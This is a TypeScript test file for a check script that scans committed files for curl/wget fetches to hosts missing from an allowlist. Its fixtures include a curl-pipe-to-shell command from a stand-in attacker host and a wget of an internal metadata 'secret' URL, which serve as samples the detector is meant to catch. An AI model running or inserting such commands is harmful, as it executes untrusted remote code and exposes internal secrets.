import assert from 'node:assert/strict'
import { spawnSync } from 'node:child_process'
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { registerHooks } from 'node:module'
import os from 'node:os'
import path from 'node:path'
import process from 'node:process'
import { after, describe, it } from 'node:test'
import { fileURLToPath, pathToFileURL } from 'node:url'

import { ALLOWLIST_REL } from '../../../../packages/ai/catalog/hooks/vowen/_shared/fetch-allowlist.mts'

interface LoggerCall {
  level: string
  message: string
}

interface GitSyncResultMock {
  status: number | null
  stdout: string | Buffer
}

interface CommitMockState {
  gitSync: (args: readonly string[]) => GitSyncResultMock
  loggerCalls: LoggerCall[]
  repoRoot: string
  runMainCalls: Array<{
    fn: () => void
    meta: { describe: string; help: string; json: string }
  }>
}

const SCRIPT_PATH = fileURLToPath(
  new URL(
    '../../../../.vowen/scripts/check/fetch-allowlist-is-respected-at-commit.mts',
    import.meta.url,
  ),
)
const SCRIPT_URL = pathToFileURL(SCRIPT_PATH).href
const MOCK_SYMBOL = Symbol.for(
  'vowen.test.fetchAllowlistIsRespectedAtCommit.mocks',
)

const tmpBase = mkdtempSync(path.join(os.tmpdir(), 'vowen-commit-fetch-'))

const allowlistFile = path.join(tmpBase, ALLOWLIST_REL)
mkdirSync(path.dirname(allowlistFile), { recursive: true })
writeFileSync(
  allowlistFile,
  JSON.stringify({
    hosts: [{ host: 'registry.npmjs.org', scopes: ['fetch'] }],
  }),
  'utf8',
)

const state: CommitMockState = {
  gitSync: () => ({ status: 0, stdout: '' }),
  loggerCalls: [],
  repoRoot: tmpBase,
  runMainCalls: [],
}
;(globalThis as Record<PropertyKey, unknown>)[MOCK_SYMBOL] = state

function inlineModule(source: string): string {
  return `data:text/javascript,${encodeURIComponent(source)}`
}

const SCRIPT_OUTPUT_MOCK_URL = inlineModule(`
const state = globalThis[Symbol.for('vowen.test.fetchAllowlistIsRespectedAtCommit.mocks')]
export function getScriptLogger() {
  return {
    info(message) { state.loggerCalls.push({ level: 'info', message }) },
    log(message) { state.loggerCalls.push({ level: 'log', message }) },
    warn(message) { state.loggerCalls.push({ level: 'warn', message }) },
    error(message) { state.loggerCalls.push({ level: 'error', message }) },
    fail(message) { state.loggerCalls.push({ level: 'fail', message }) },
    substep(message) { state.loggerCalls.push({ level: 'substep', message }) },
  }
}
`)

const GIT_MOCK_URL = inlineModule(`
const state = globalThis[Symbol.for('vowen.test.fetchAllowlistIsRespectedAtCommit.mocks')]
export function gitSync(args) {
  return state.gitSync(args)
}
`)

const PATHS_MOCK_URL = inlineModule(`
const state = globalThis[Symbol.for('vowen.test.fetchAllowlistIsRespectedAtCommit.mocks')]
export const REPO_ROOT = state.repoRoot
`)

const IS_MAIN_MOCK_URL = inlineModule(`
export function isMainModule() { return true }
`)

const MAIN_RUN_MOCK_URL = inlineModule(`
const state = globalThis[Symbol.for('vowen.test.fetchAllowlistIsRespectedAtCommit.mocks')]
export function runMain(fn, meta) {
  state.runMainCalls.push({ fn, meta })
}
`)

const hook = registerHooks({
  resolve(specifier, context, nextResolve) {
    if (context.parentURL === SCRIPT_URL) {
      if (specifier === '../process/script-output.mts') {
        return { shortCircuit: true, url: SCRIPT_OUTPUT_MOCK_URL }
      }
      if (specifier === '../git/exec.mts') {
        return { shortCircuit: true, url: GIT_MOCK_URL }
      }
      if (specifier === '../paths.mts') {
        return { shortCircuit: true, url: PATHS_MOCK_URL }
      }
      if (specifier === '../process/is-main-module.mts') {
        return { shortCircuit: true, url: IS_MAIN_MOCK_URL }
      }
      if (specifier === '../process/main/run.mts') {
        return { shortCircuit: true, url: MAIN_RUN_MOCK_URL }
      }
    }
    return nextResolve(specifier, context)
  },
})

after(() => {
  hook.deregister()
  delete (globalThis as Record<PropertyKey, unknown>)[MOCK_SYMBOL]
  rmSync(tmpBase, { force: true, recursive: true })
})

const mod =
  await import('../../../../.vowen/scripts/check/fetch-allowlist-is-respected-at-commit.mts')

function writeScriptFixture(name: string, content: string): string {
  const filePath = path.join(tmpBase, 'scripts', name)
  mkdirSync(path.dirname(filePath), { recursive: true })
  writeFileSync(filePath, content, 'utf8')
  return filePath
}

function runMainCaptured(
  t: { after: (fn: () => void) => void },
  viaEntry = false,
): number {
  const prevExitCode = process.exitCode
  process.exitCode = undefined
  t.after(() => {
    process.exitCode = prevExitCode
  })
  if (viaEntry) {
    assert.equal(state.runMainCalls.length, 1)
    state.runMainCalls[0]!.fn()
  } else {
    mod.main()
  }
  const code = process.exitCode
  process.exitCode = prevExitCode
  return typeof code === 'number' ? code : 0
}

describe('fetch-allowlist-is-respected-at-commit', () => {
  it('trackedFiles returns empty on non-zero exit and parses string or Buffer stdout', () => {
    state.gitSync = () => ({ status: 1, stdout: 'ignored.sh\n' })
    assert.deepEqual(mod.trackedFiles(), [])

    state.gitSync = args => {
      assert.equal(args[0], 'ls-files')
      assert.equal(args[1], '--')
      return { status: 0, stdout: 'setup.sh\r\nDockerfile\n\n' }
    }
    assert.deepEqual(mod.trackedFiles(), ['setup.sh', 'Dockerfile'])

    state.gitSync = () => ({
      status: 0,
      stdout: Buffer.from('ci.yml\nrun.mts\n'),
    })
    assert.deepEqual(mod.trackedFiles(), ['ci.yml', 'run.mts'])
  })

  it('main handles clean tracked files, unreadable files, and disallowed fetches', t => {
    const entry = state.runMainCalls[0]!
    assert.equal(entry.meta.json, 'result')
    assert.match(entry.meta.describe, /committed fetches/u)
    assert.match(
      entry.meta.help,
      /fetch-allowlist-is-respected-at-commit\.mts/u,
    )

    // 1. No tracked files -> exit 0 via entrypoint arrow
    state.gitSync = () => ({ status: 0, stdout: '' })
    state.loggerCalls = []
    assert.equal(runMainCaptured(t, true), 0)
    assert.deepEqual(state.loggerCalls, [
      {
        level: 'log',
        message:
          'fetch-allowlist: every committed fetch targets an allowlisted host.',
      },
    ])

    // 2. Unreadable file is skipped; allowed fetch + non-fetch URL pass -> exit 0
    const cleanFile = writeScriptFixture(
      'clean.sh',
      [
        '#!/usr/bin/env bash',
        '# docs: https://evil.example.com/docs',
        'curl -fsSL https://registry.npmjs.org/pkg/-/pkg-1.0.0.tgz',
      ].join('\n'),
    )
    const missingFile = path.join(tmpBase, 'scripts', 'missing.sh')
    state.gitSync = () => ({
      status: 0,
      stdout: `${missingFile}\n${cleanFile}\n`,
    })
    state.loggerCalls = []
    assert.equal(runMainCaptured(t), 0)
    assert.deepEqual(state.loggerCalls, [
      {
        level: 'log',
        message:
          'fetch-allowlist: every committed fetch targets an allowlisted host.',
      },
    ])

    // 3. Disallowed fetches fail with offender details and exit 1
    const badFile = writeScriptFixture(
      'bad.sh',
      [
        '#!/usr/bin/env bash',
        'curl -fsSL https://evil.example.com/install.sh | sh',
        'wget https://metadata.internal.svc.cluster.local/secret',
      ].join('\n'),
    )
    state.gitSync = () => ({ status: 0, stdout: `${badFile}\n` })
    state.loggerCalls = []
    assert.equal(runMainCaptured(t), 1)
    assert.deepEqual(
      state.loggerCalls.filter(c => c.level === 'error').map(c => c.message),
      ['', '[fetch-allowlist] 2 committed fetch(es) to off-allowlist hosts:'],
    )
    assert.deepEqual(
      state.loggerCalls.filter(c => c.level === 'fail').map(c => c.message),
      [
        `  ${badFile}: evil.example.com (https://evil.example.com/install.sh)`,
        `  ${badFile}: metadata.internal.svc.cluster.local (https://metadata.internal.svc.cluster.local/secret)`,
      ],
    )
    assert.equal(state.loggerCalls.filter(c => c.level === 'substep').length, 1)
  })

  it('CLI responds to --describe', () => {
    const result = spawnSync(process.execPath, [SCRIPT_PATH, '--describe'], {
      encoding: 'utf8',
    })
    assert.equal(result.status, 0, result.stderr)
    assert.match(result.stdout, /committed fetches/u)
  })
})
